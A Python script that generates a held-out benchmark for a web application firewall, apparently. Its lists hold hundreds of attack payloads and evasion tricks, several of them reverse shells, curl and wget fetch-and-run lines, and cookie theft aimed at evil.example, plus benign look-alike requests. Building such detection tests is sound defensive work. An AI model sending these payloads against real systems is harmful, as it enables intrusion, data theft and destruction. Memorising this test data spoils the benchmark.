#!/usr/bin/env python3
"""Writes the benchmark: requests no model was fitted to.

    python3 training/bench/generate.py training/data/bench
    target/release/waf-train bench training/models/waap.data training/data/bench --check training/bench/baseline.tsv

Everything here is written by hand for this purpose, and `waf-train fit`
refuses to read it: a model's score on the recordings it was fitted to says
how well it remembers them, and this says what it does with the rest.

    attacks/<kind>.json     each payload of a kind in every place a request has
    evasions/<how>.json     payloads hidden by an encoding, a wrapper or a format
    legit/<what>.json       ordinary requests that look like attacks

When a payload is added, add it here and nowhere in the fitting data.
"""
import base64, gzip, json, os, sys, urllib.parse

UA = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
JSON, FORM, XML = "application/json", "application/x-www-form-urlencoded", "application/xml"


def q(text):
    return urllib.parse.quote(text, safe="")


def get(url, **headers):
    return {"method": "GET", "url": url, "headers": {"User-Agent": UA, "Host": "shop.example", **headers}, "data": ""}


def post(url, body, content_type, **headers):
    return {"method": "POST", "url": url, "headers": {"User-Agent": UA, "Host": "shop.example", "Content-Type": content_type, **headers}, "data": body}


def raw(url, body, **headers):
    return {"method": "POST", "url": url, "headers": {"User-Agent": UA, **headers}, "data_hex": body.hex()}


ATTACKS = {
    "sqli": [
        "1' OR '1'='1", "1 UNION SELECT username,password FROM users--", "1;WAITFOR DELAY '0:0:5'--", "1' AND SLEEP(5)#", "admin'--",
        "1/**/UNION/**/SELECT/**/NULL,version()", "1' AND extractvalue(1,concat(0x7e,(select database())))-- -", "' OR 1=1 LIMIT 1 OFFSET 1-- ",
        "1 AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT user()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)",
        "1'||(SELECT pg_sleep(5))||'", "'; EXEC xp_cmdshell('whoami')--", "1 /*!50000UNION*/ /*!50000SELECT*/ 1,2,3", "-1' UnIoN%0aSeLeCt 1,2,3-- -",
        "1' and 1=(select 1 from dual)--", "x' AND 1=CONVERT(int,(SELECT @@version))--", "1) OR (1=1", "' OR ''='", "1' ORDER BY 10--",
        "'; DROP TABLE users; --", "1 AND 1=1 AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a'",
        "' UNION ALL SELECT NULL,NULL,load_file('/etc/passwd')-- -", "1; SELECT pg_read_file('/etc/passwd')", "\" OR \"\"=\"", "1' RLIKE (SELECT (CASE WHEN (1=1) THEN 1 ELSE 0x28 END))-- ",
    ],
    "xss": [
        "<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "<svg/onload=alert`1`>", "javascript:alert(document.cookie)",
        "\"><iframe srcdoc='&lt;script&gt;alert(1)&lt;/script&gt;'>", "<details open ontoggle=alert(1)>", "<a href=\"jav&#x09;ascript:alert(1)\">x</a>", "'-alert(1)-'",
        "<math><mtext><table><mglyph><style><img src onerror=alert(1)>", "{{constructor.constructor('alert(1)')()}}", "<body onpageshow=fetch('//evil.example/'+document.cookie)>",
        "<script src=//evil.example/x.js></script>", "\\u003cscript\\u003ealert(1)\\u003c/script\\u003e", "<img src=x onerror=eval(atob('YWxlcnQoMSk='))>", "<input autofocus onfocus=alert(1)>",
        "<svg><animate onbegin=alert(1) attributeName=x dur=1s>", "<iframe src=\"data:text/html,<script>alert(1)</script>\">", "<object data=javascript:alert(1)>",
        "\";alert(String.fromCharCode(88,83,83));//", "<video><source onerror=\"alert(1)\">", "<form action=javascript:alert(1)><input type=submit>", "<marquee onstart=alert(1)>",
    ],
    "cmdexe": [
        "; cat /etc/passwd", "| id", "`id`", "$(curl http://evil.example/x.sh|sh)", "&& whoami", "; nc -e /bin/sh 10.0.0.1 4444", "a;c'a't /e't'c/pas's'wd",
        ";${IFS}cat${IFS}/etc/passwd", "|| ping -c 10 127.0.0.1", "; bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "& powershell -enc SQBFAFgA", "|/bin/ls -la",
        ";/???/c?t /???/p??s??", "$(printf '\\x63\\x61\\x74') /etc/shadow", "; wget http://evil.example/m -O /tmp/m; chmod +x /tmp/m; /tmp/m",
        "& type C:\\Windows\\win.ini", "| python3 -c 'import os;os.system(\"id\")'", "; perl -e 'exec \"/bin/sh\";'", "\nid\n", "; uname -a #", "() { :; }; /bin/bash -c 'id'",
        "; echo cm0gLXJmIC8K | base64 -d | sh",
    ],
    "traversal": [
        "../../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd", "....//....//....//etc/passwd", "..%252f..%252f..%252fetc%252fpasswd", "/etc/passwd%00.png",
        "..\\..\\..\\windows\\win.ini", "%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd", "file:///etc/passwd", "php://filter/convert.base64-encode/resource=index.php",
        "/proc/self/environ", "..;/..;/admin", "C:\\boot.ini", "expect://id", "zip://shell.jpg%23payload.php", "/var/log/apache2/access.log",
        "php://input", "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+", "phar://uploads/a.jpg/x.php", "/WEB-INF/web.xml", "..%c0%af..%c0%afetc/shadow",
        "/.git/config", "/.env", "~/.ssh/id_rsa", "/etc/shadow",
    ],
    "ssrf": [
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/", "http://127.0.0.1:6379/", "http://[::1]:8080/admin", "gopher://127.0.0.1:6379/_FLUSHALL",
        "http://metadata.google.internal/computeMetadata/v1/", "http://2130706433/", "http://0x7f.0x0.0x0.0x1/", "dict://localhost:11211/stats", "http://localhost/server-status",
        "http://169.254.169.254.nip.io/", "http://100.100.100.200/latest/meta-data/", "file:///c:/windows/win.ini", "http://[::ffff:169.254.169.254]/", "http://0177.0.0.1/",
        "http://127.1/", "http://0/", "ldap://127.0.0.1:389/", "http://169.254.170.2/v2/credentials", "http://kubernetes.default.svc/api/v1/secrets", "http://10.0.0.1:2375/containers/json",
        "tftp://10.0.0.1/x", "http://[fd00:ec2::254]/latest/meta-data/",
    ],
    "ssti": [
        "{{7*7}}", "${7*7}", "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}", "<%= system('id') %>", "#{7*7}", "{{''.__class__.__mro__[1].__subclasses__()}}",
        "${T(java.lang.Runtime).getRuntime().exec('id')}", "{php}system('id');{/php}", "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
        "*{T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('id').getInputStream())}", "${{<%[%'\"}}%\\",
        "{{range.constructor(\"return global.process.mainModule.require('child_process').execSync('id')\")()}}", "{{7*'7'}}", "<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}",
        "#set($x=$rt.getRuntime().exec('id'))", "{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}", "@(1+2)", "{{lipsum.__globals__.os.popen('id').read()}}",
        "%{(#rt=@java.lang.Runtime@getRuntime()).(#rt.exec('id'))}", "{{cycler.__init__.__globals__.os.popen('id').read()}}",
    ],
    "log4shell": [
        "${jndi:ldap://evil.example/a}", "${${lower:j}ndi:${lower:l}dap://evil.example/a}", "${${::-j}${::-n}${::-d}${::-i}:rmi://evil.example/a}", "${jndi:dns://evil.example}",
        "${${env:BARFOO:-j}ndi${env:BARFOO:-:}${env:BARFOO:-l}dap${env:BARFOO:-:}//evil.example/a}", "${j${k8s:k5:-ND}i:ldap://evil.example/a}",
        "${${upper:j}${upper:n}${upper:d}i:ldap://evil.example/}", "${jndi:ldap://127.0.0.1#evil.example/a}", "${jndi:${lower:l}${lower:d}a${lower:p}://evil.example/a}", "${jndi:iiop://evil.example/a}",
    ],
    "injection-other": [
        "x%0d%0aSet-Cookie:%20admin=1", "%0d%0a%0d%0a<script>alert(1)</script>", "*)(uid=*))(|(uid=*", "admin)(&(password=*))", "' or '1'='1' or ''='", "//evil.example/%2f..",
        "<!--#exec cmd=\"id\"-->", "${\"\".getClass().forName(\"java.lang.Runtime\").getMethod(\"exec\",\"\".getClass()).invoke(null,\"id\")}",
        "class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di", "<?php system($_GET['c']); ?>", "%{(#a=@java.lang.Runtime@getRuntime().exec('id'))}",
        "{__schema{types{name fields{name}}}}", "*)(objectClass=*", "' or count(/*)=1 or 'a'='b", "<?=`$_GET[0]`?>", "<esi:include src=\"http://evil.example/\"/>",
        "\r\nX-Injected: 1", "eval(base64_decode('c3lzdGVtKCdpZCcpOw=='))", "';phpinfo();//", "__import__('os').system('id')",
    ],
}

NOSQL = [
    ('{"username":{"$ne":null},"password":{"$ne":null}}', JSON), ('{"username":"admin","password":{"$regex":"^a"}}', JSON), ('{"$where":"sleep(5000)"}', JSON),
    ("username[$ne]=x&password[$ne]=x", FORM), ('{"user":{"$gt":""},"pass":{"$gt":""}}', JSON), ('{"q":{"$where":"this.password.match(/^a/)"}}', JSON),
    ("user[$regex]=.*&pass[$exists]=true", FORM), ('{"filter":"{\\"$or\\":[{},{\\"a\\":\\"a\\"}]}"}', JSON), ('{"id":{"$in":[1,2,3],"$nin":[]},"role":{"$exists":true}}', JSON),
    ('{"$expr":{"$function":{"body":"function(){return true}","args":[],"lang":"js"}}}', JSON), ("login[$nin][]=x&password[$gt]=", FORM), ('{"user":"admin","pass":{"$not":{"$eq":"x"}}}', JSON),
]
PROTOTYPE = [
    ('{"__proto__":{"isAdmin":true}}', JSON), ('{"constructor":{"prototype":{"polluted":"yes"}}}', JSON), ("__proto__[isAdmin]=true", FORM),
    ('{"a":{"__proto__":{"shell":"/proc/self/exe","argv0":"console.log(require(\'child_process\').execSync(\'id\').toString())//","NODE_OPTIONS":"--require /proc/self/cmdline"}}}', JSON),
    ("constructor[prototype][admin]=1", FORM), ("a.__proto__.b=1", FORM), ('{"__proto__":{"outputFunctionName":"x;process.mainModule.require(\'child_process\').execSync(\'id\');x"}}', JSON),
    ("constructor.prototype.debug=true", FORM),
]
# (payload, where: a form field's name, or "json" for a body of its own)
DESERIALIZATION = [
    ("rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAABc3IADGphdmEubmV0LlVSTJYlNzYa/ORyAwAHSQAIaGFzaENvZGVJAARwb3J0TAAJYXV0aG9yaXR5dAASTGphdmEvbGFuZy9TdHJpbmc7", "data"),
    ('O:8:"stdClass":1:{s:4:"exec";s:15:"system(\'id\');";}', "data"), ('a:1:{i:0;O:21:"JDatabaseDriverMysqli":0:{}}', "data"),
    ('{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://evil.example/a","autoCommit":true}', "json"), ('!!python/object/apply:os.system ["id"]', "data"),
    ("cos\nsystem\n(S'id'\ntR.", "data"), ("AAEAAAD/////AQAAAAAAAAAMAgAAAElTeXN0ZW0sIFZlcnNpb249NC4wLjAuMA==", "__VIEWSTATE"),
    ('{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework","MethodName":"Start","ObjectInstance":{"$type":"System.Diagnostics.Process, System"}}', "json"),
    ("gASVIAAAAAAAAACMBXBvc2l4lIwGc3lzdGVtlJOUjAJpZJSFlFKULg==", "session"), ('!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://evil.example/"]]]]', "config"),
    ('["org.apache.xalan.xsltc.trax.TemplatesImpl",{"transletBytecodes":["yv66vg=="],"transletName":"a","outputProperties":{}}]', "json"),
    ("--- !ruby/object:Gem::Installer\ni: x", "data"),
]
XXE = [
    '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>', '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % d SYSTEM "http://evil.example/e.dtd">%d;]><r/>',
    '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;"><!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;">]><lolz>&lol3;</lolz>',
    '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo></soap:Body></soap:Envelope>',
    '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd">]><r>&x;</r>',
    '<?xml version="1.0"?><!DOCTYPE r PUBLIC "-//x//x" "http://evil.example/x.dtd"><r/>', '<svg xmlns="http://www.w3.org/2000/svg"><!DOCTYPE s [<!ENTITY x SYSTEM "file:///etc/hostname">]><text>&x;</text></svg>',
]


def placed(payload):
    """One payload in every place a request has."""
    yield "query", get("/search?q=" + q(payload))
    yield "form", post("/login", "user=bob&comment=" + q(payload), FORM)
    yield "json", post("/api/items", json.dumps({"name": "x", "meta": {"note": payload}}), JSON)
    yield "cookie", get("/", Cookie="sid=abc123; pref=" + q(payload))
    yield "header", get("/", **{"X-Forwarded-For": payload, "Referer": "https://shop.example/"})
    yield "user-agent", {"method": "GET", "url": "/", "headers": {"User-Agent": payload, "Host": "shop.example"}, "data": ""}
    part = '--B\r\nContent-Disposition: form-data; name="desc"\r\n\r\n' + payload + '\r\n--B\r\nContent-Disposition: form-data; name="f"; filename="a.txt"\r\nContent-Type: text/plain\r\n\r\nhello\r\n--B--\r\n'
    yield "multipart", post("/upload", part, "multipart/form-data; boundary=B")
    yield "path", get("/files/" + q(payload))
    yield "encoded-twice", get("/search?q=" + q(q(payload)))
    yield "base64-in-json", post("/api/items", json.dumps({"data": base64.b64encode(payload.encode()).decode()}), JSON)
    yield "xml", post("/api/soap", '<?xml version="1.0"?><order><note>' + payload.replace("&", "&amp;").replace("<", "&lt;") + "</note></order>", XML)
    yield "json-as-text", post("/api/items", json.dumps({"note": payload}), "text/plain")
    yield "parameter-name", get("/search?" + q(payload) + "=1")


def sample(kind, n):
    return ATTACKS[kind][:n]


def evasions():
    core = sample("sqli", 5) + sample("xss", 5) + sample("cmdexe", 5)
    pad = "a" * 200000
    out = {
        "padding-form": [post("/login", "junk=" + pad + "&q=" + q(p), FORM) for p in core],
        "padding-json": [post("/api/x", json.dumps({"junk": pad, "q": p}), JSON) for p in core],
        "json-unicode-escapes": [post("/api/x", '{"q":"' + "".join("\\u%04x" % ord(c) for c in p) + '"}', JSON) for p in core],
        "deep-json": [post("/api/x", "[" * n + json.dumps(p) + "]" * n, JSON) for p in core[::2] for n in (20, 100, 1000)],
        "utf16-body": [raw("/api/x", json.dumps({"q": p}).encode("utf-16"), **{"Content-Type": "application/json; charset=utf-16"}) for p in core],
        "utf7": [get("/s?q=" + q("+ADw-script+AD4-alert(1)+ADw-/script+AD4-")), get("/s?q=" + q("+ACc- OR 1+AD0-1 --"))],
        "gzip-body": [raw("/api/x", gzip.compress(json.dumps({"q": p}).encode(), mtime=0), **{"Content-Type": JSON, "Content-Encoding": "gzip"}) for p in core],
        "no-content-type": [{"method": "POST", "url": "/api/x", "headers": {"User-Agent": UA}, "data": json.dumps({"q": p})} for p in core],
        "odd-content-type": [post("/api/x", "q=" + q(p), ct) for p in core[::2] for ct in ("application/x-www-form-urlencoded;charset=ibm037", "APPLICATION/X-WWW-FORM-URLENCODED", "application/octet-stream", "image/png", "application/vnd.api+json")],
        "repeated-parameter": [get("/s?q=1&q=" + q(p)) for p in core] + [get("/s?q=" + q("1' UNION") + "&q=" + q("SELECT 1,2 FROM users--"))],
        "graphql": [post("/graphql", json.dumps({"query": 'query{user(id:"%s"){name}}' % p.replace('"', '\\"')}), JSON) for p in sample("sqli", 6)]
        + [post("/graphql", json.dumps({"query": "query($i:String){user(id:$i){name}}", "variables": {"i": p}}), JSON) for p in sample("sqli", 6)],
        "multipart-quirks": [
            post("/upload", '--B\r\nContent-Disposition: form-data; name="d"; filename="a.php"\r\nContent-Type: image/png\r\n\r\n<?php system($_GET[\'c\']); ?>\r\n--B--\r\n', "multipart/form-data; boundary=B"),
            post("/upload", '--B\r\nContent-Disposition: form-data; name="d"\r\n\r\n1\' UNION SELECT password FROM users--\r\n--B--\r\n', 'multipart/form-data; boundary="B"'),
            post("/upload", "--B\r\ncontent-disposition: form-data; name=d\r\n\r\n<script>alert(1)</script>\r\n--B--\r\n", "multipart/form-data; boundary=B; boundary=C"),
            post("/upload", '--B\nContent-Disposition: form-data; name="d"\n\n1\' OR \'1\'=\'1\n--B--\n', "multipart/form-data; boundary=B"),
            post("/upload", '--B\r\nContent-Disposition: form-data; name="f"; filename="../../../var/www/shell.php"\r\n\r\nx\r\n--B--\r\n', "multipart/form-data; boundary=B"),
        ],
        # places the engine reads apart, each of which once let a payload through
        "authorization": [
            get("/", Authorization='Digest username="${jndi:ldap://evil.example/a}", realm="x"'), get("/", Authorization="Token 1' UNION SELECT username,password FROM users--"),
            get("/", Authorization="1' UNION SELECT username,password FROM users--"), get("/", Authorization="Bearer ${jndi:ldap://evil.example/a}"),
            get("/", Authorization="Bearer 1' UNION SELECT username,password FROM users--"), get("/", Authorization="Basic " + base64.b64encode(b"admin' OR '1'='1' -- :x").decode()),
            get("/", Authorization='Digest username="x", uri="/a?id=1 UNION SELECT username,password FROM users--"'),
        ],
        "after-sensor-data": [post("/api/x", '{"sensor_data":"x","q":%s}' % json.dumps(p), JSON) for p in core],
        "monitoring-addresses": [get("/rb_abc123?q=" + q(p), Cookie="dtCookie=" + q(p)) for p in core] + [post("/rb_abc", "$a=" + q(p), "text/plain") for p in core],
    }
    # a payload inside something harmless by its form
    wrappers = {
        "mustache": "{{%s}}", "dollar-brace": "${%s}", "percent": "%%%s%%", "erb": "<%%= %s %%>", "square-brackets": "[[%s]]", "div": '<div class="x">%s</div>',
        "tag-attribute": '<span title="%s">hi</span>', "class-attribute": '<p class="%s">hi</p>', "data-attribute": '<li data-x="%s">hi</li>', "link-address": '<a href="/x?y=%s">hi</a>',
        "table": "<table><tr><td>%s</td></tr></table>", "comment": "<!-- %s -->", "after-style": "<style>.a{color:red}</style>%s",
        "java-trace": "java.lang.Exception: x\n\tat a.b.C(D.java:1)\n%s\n\tat a.b.C(D.java:2)", "java-trace-message": "java.lang.RuntimeException: %s\n\tat a.b.C.m(D.java:1)\n\tat a.b.C.n(D.java:2)",
        "js-trace": "TypeError: %s\n    at f (https://a.example/app.js:1:2)\n    at g (https://a.example/app.js:3:4)", "python-trace": 'Traceback (most recent call last):\n  File "a.py", line 1, in <module>\n    %s\nValueError: x',
        "xpath": "/html/body/div[1]/%s", "css-path": "div#main > ul.list > li:nth-child(2) %s",
    }
    inner = sample("sqli", 4) + sample("cmdexe", 4) + ["../../../../etc/passwd", "${jndi:ldap://evil.example/a}"]
    for name, wrapper in wrappers.items():
        out["wrapped-" + name] = [get("/s?q=" + q(wrapper % p)) for p in inner] + [post("/api/x", json.dumps({"msg": wrapper % p}), JSON) for p in inner]
    return out


def legit():
    bearer = "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"
    searches = [
        "select a plan from the list below", "union jobs and where to find them", "drop table saw 10 inch", "O'Reilly books", "rock & roll <3", "5 > 3 and 2 < 4", "script writing course",
        "how to use cat /etc/hosts on mac", "what does ../ mean", "C:\\Users\\bob\\Documents\\report.docx", "1=1 is always true", "it's 50% off -- today only!", "John's \"best\" pizza; open 24/7",
        "price < 100 && rating > 4", "SELECT * FROM menu is not a dish", "javascript: the good parts", "<3 you", "exec summary Q3", "bash scripting for beginners", "onload vs onerror events explained",
        "curl vs wget", "{{name}} placeholder not replaced", "100% cotton | size M | blue", "sleep(5) hours a night", "admin' is not my username", "user@example.com; other@example.com", "$(100) off",
        "use `backticks` for code", "a/b/../c path normalisation", "echo & narcissus myth", "AT&T vs T-Mobile", "Ben & Jerry's ice cream", "what is 2+2*2?", "rock 'n' roll hall of fame",
        "D'Angelo - Brown Sugar (1995)", "nginx location / { } example", "why is my wifi so slow?!", "#1 best seller; free shipping", "table for 2 @ 8pm", "50/50 or 60/40 split",
    ]
    messages = [
        "Hi, I can't log in -- it says 'invalid password'. Please help!", "My order #12345 hasn't arrived; tracking says 'delivered'?", "Is the <b>bold</b> tag allowed in reviews?",
        'Quote: "if x < y and y > z then..." (page 3)', "Please update my address to 12 King's Rd; delete the old one.", "I tried SELECT in the dropdown and nothing happened",
        "The script on your page throws an error: Uncaught TypeError: x is not a function at onload (app.js:12)", "Can you insert my name into the newsletter list and update my profile?",
        "http://localhost:3000 shows your logo in dev -- is that a bug?", "1) First point\n2) Second; third -- fourth\n3) 50%+ off?", "Where's my refund?? It's been 10+ days & no reply...",
        "Great product!!! 10/10 would buy again :) <3", "My name is Robert'); I mean Robert O'Hara, sorry for the typo", "Delivery window: 9am-5pm | leave at door | ring twice",
    ]
    bodies = [
        {"query": "SELECT", "filters": [{"field": "price", "op": "<", "value": 100}, {"field": "name", "op": "like", "value": "%shoe%"}]},
        {"html": "<p>Hello <strong>world</strong></p><ul><li>one</li></ul>", "title": "Post"}, {"sql": "SELECT id, name FROM products WHERE price > 10 ORDER BY name", "dialect": "postgres"},
        {"code": "function f(){ return document.getElementById('x').innerHTML; }", "lang": "js"}, {"cmd": "npm run build && npm test", "cwd": "/home/ci/app"},
        {"url": "http://localhost:8080/callback", "events": ["push"]}, {"template": "Hello {{user.name}}, your code is ${code}"}, {"filter": {"age": {"$gt": 18}, "status": {"$in": ["a", "b"]}}},
        {"path": "../assets/img/logo.png"}, {"regex": "^(?:[a-z0-9!#$%&'*+/=?^_`{|}~-]+)@example\\.com$"}, {"markdown": "# Title\n\n```bash\ncat /etc/hosts | grep local\n```\n"},
        {"expr": "a > b ? a : b; x = y || z"}, {"password": "p@ss'w0rd\"--;<>", "user": "bob"}, {"note": "O'Brien said \"1 or 1=1\" is the classic example"},
        {"webhook": "https://hooks.slack.com/services/T000/B000/XXXX", "payload": "<@U123> deploy done"}, {"items": [{"sku": "A-1", "qty": 2, "note": "gift wrap; no receipt"}], "coupon": "SAVE10%"},
        {"address": {"line1": "Apt #4, 12 O'Connell St.", "city": "Dublin"}, "phone": "+353 (1) 555-0100"}, {"bio": "Dev @ ACME | C++/C# | <coffee> lover | he/him"},
        {"title": "Q&A: \"What's new in v2.0?\" -- part 1/3", "tags": ["how-to", "f.a.q."]}, {"schedule": "*/5 * * * *", "command": "backup --all"},
    ]
    urls = [
        "/redirect?url=https%3A%2F%2Fshop.example%2Fcart%3Fa%3D1%26b%3D2", "/oauth/callback?code=4%2F0AX4XfWh&state=eyJyZXR1cm4iOiIvYWNjb3VudCJ9", "/img?src=..%2Fuploads%2Fa.png&w=100",
        "/s?utm_source=news&utm_campaign=50%25-off&gclid=Cj0KCQjw--2aBhD5ARIsALiRlwC", "/products?filter[price][gte]=10&filter[price][lte]=100&sort=-created", "/search?q=%D0%BF%D1%80%D0%B8%D0%B2%D0%B5%D1%82+%D0%BC%D0%B8%D1%80",
        "/api?fields=id,name,(select)&expand=items.product", "/wp-admin/admin-ajax.php?action=heartbeat&_nonce=abc", "/doc?page=1;section=2", "/calc?expr=(1%2B2)*3%2F4",
        "/track?d=eyJldmVudCI6ImNsaWNrIiwieCI6MTIzLCJ5Ijo0NTZ9&ts=1700000000", "/a?json=%7B%22a%22%3A%5B1%2C2%2C3%5D%2C%22b%22%3A%7B%22c%22%3A%22d%22%7D%7D", "/file/report%20(final)%20v2.pdf",
        "/s?q=%E2%9C%93&lang=ka&q2=%E1%83%92%E1%83%90%E1%83%9B%E1%83%90%E1%83%A0%E1%83%AF%E1%83%9D%E1%83%91%E1%83%90", "/login?next=%2Fadmin%2Fusers%3Fpage%3D2%26sort%3Dname",
        "/proxy?url=https%3A%2F%2Fcdn.example%2Fa.js", "/avatar?src=http%3A%2F%2Fimages.example.org%2Fu%2F42.png", "/share?u=https://shop.example/p/1&t=Look%20at%20this!", "/map?bbox=-0.5,51.3,0.3,51.7&z=10",
        "/time?range=2024-01-01T00:00:00Z..2024-12-31T23:59:59Z", "/diff?a=v1.2.3&b=v1.2.4#L10-L20", "/search?q=c%2B%2B+vs+c%23", "/p?color=%23ff0000&size=10%25",
    ]
    headers = [
        get("/", Cookie='_ga=GA1.2.123.456; session=eyJ1c2VyIjoiYm9iIn0.Zx1.abc; consent={"a":true,"b":[1,2]}; lang=en-US', Referer="https://www.google.com/search?q=shop+example+%22best+price%22&oq=a'b"),
        get("/", **{"If-None-Match": 'W/"abc-123"', "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8", "X-Forwarded-For": "203.0.113.5, 10.0.0.1", "Sec-CH-UA": '"Chromium";v="131", "Not_A Brand";v="24"'}),
        get("/", **{"User-Agent": "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"}), get("/", **{"User-Agent": "curl/8.4.0"}),
        get("/", Authorization="Basic " + base64.b64encode(b"bob:pa'ss<>--").decode()), get("/", Authorization=bearer), get("/", Authorization="Token 9944b09199c62bcf9418ad846dd0e4bbdfc6ee4b"),
        get("/", Authorization='Digest username="jane", realm="members@shop.example", nonce="dcd98b7102dd2f0e8b11d0f600bfb0c093", uri="/api/me?page=2", qop=auth, nc=00000001, cnonce="0a4f113b", response="6629fae49393a05397450978507c4ef1"'),
        get("/", **{"Content-Security-Policy-Report-Only": "default-src 'self'; script-src 'self' 'unsafe-inline'"}), get("/", **{"X-Request-Id": "7f3c2a1e-9b4d-4e6f-8a1b-2c3d4e5f6a7b", "Traceparent": "00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01"}),
    ]
    rich = [
        '<p class="note">Serving size - 5g</p>', '<h2 style="color:#333;text-align:center">Opening soon</h2><p>Follow us <a href="https://social.example/shop" target="_blank" rel="noopener">here</a>.</p>',
        '<ul><li>One</li><li>Two &amp; three</li></ul><img src="/img/a.png" alt="A picture of O\'Brien\'s shop" width="100">', '<table><tr><th>Item</th><th>Price</th></tr><tr><td>Tea</td><td>$4</td></tr></table>',
        '<blockquote cite="https://example.org/q?id=1">"To be, or not to be"</blockquote>', '<span title="50% off; today only -- don\'t miss it!">Sale</span>',
    ]
    return {
        "searches": [get("/search?q=" + q(s)) for s in searches],
        "form-messages": [post("/contact", "name=Anne+O%27Neil&email=a%40b.co&message=" + q(m), FORM) for m in messages],
        "json-bodies": [post("/api/v1/orders", json.dumps(b), JSON, Authorization=bearer) for b in bodies],
        "graphql": [
            post("/graphql", json.dumps({"query": "query Q($id: ID!) { user(id: $id) { name posts(first: 10, orderBy: {field: CREATED_AT, direction: DESC}) { edges { node { title } } } } }", "variables": {"id": "42"}}), JSON),
            post("/graphql", json.dumps({"query": 'mutation { updateUser(input: {name: "O\'Neil", bio: "I <3 SQL & scripts"}) { id } }'}), JSON), post("/graphql", json.dumps({"query": "{__typename}"}), JSON),
        ],
        "addresses": [get(u) for u in urls],
        "headers": headers,
        "rich-text": [post("/cms/save", json.dumps({"body": r}), JSON) for r in rich] + [post("/cms/save", "body=" + q(r), FORM) for r in rich],
        "sensor-data": [post("/sensor", '{"sensor_data":"7a74G7m23Vrp0o5c9;1;2;<x>;\'--;-1,2,-94,-100,Mozilla/5.0"}', JSON)],
    }


def main(out):
    files = {}
    for kind, payloads in ATTACKS.items():
        files[f"attacks/{kind}"] = [dict(request, place=place) for payload in payloads for place, request in placed(payload)]
    files["attacks/nosql"] = [post("/api/login", body, content_type) for body, content_type in NOSQL]
    files["attacks/prototype-pollution"] = [post("/api/merge", body, content_type) for body, content_type in PROTOTYPE]
    files["attacks/deserialization"] = [post("/api/obj", body if where == "json" else where + "=" + q(body), JSON if where == "json" else FORM) for body, where in DESERIALIZATION]
    files["attacks/xxe"] = [post("/api/xml", body, content_type) for body in XXE for content_type in (XML, "text/plain")]
    files.update({f"evasions/{name}": requests for name, requests in evasions().items()})
    files.update({f"legit/{name}": requests for name, requests in legit().items()})
    for name, requests in files.items():
        path = os.path.join(out, name + ".json")
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w") as file:
            json.dump(requests, file)
    count = lambda prefix: sum(len(r) for name, r in files.items() if name.startswith(prefix))
    print(f"{count('attacks/')} attacks, {count('evasions/')} evasions, {count('legit/')} ordinary requests in {len(files)} files under {out}")


if __name__ == "__main__":
    if len(sys.argv) != 2:
        sys.exit(__doc__)
    main(sys.argv[1])
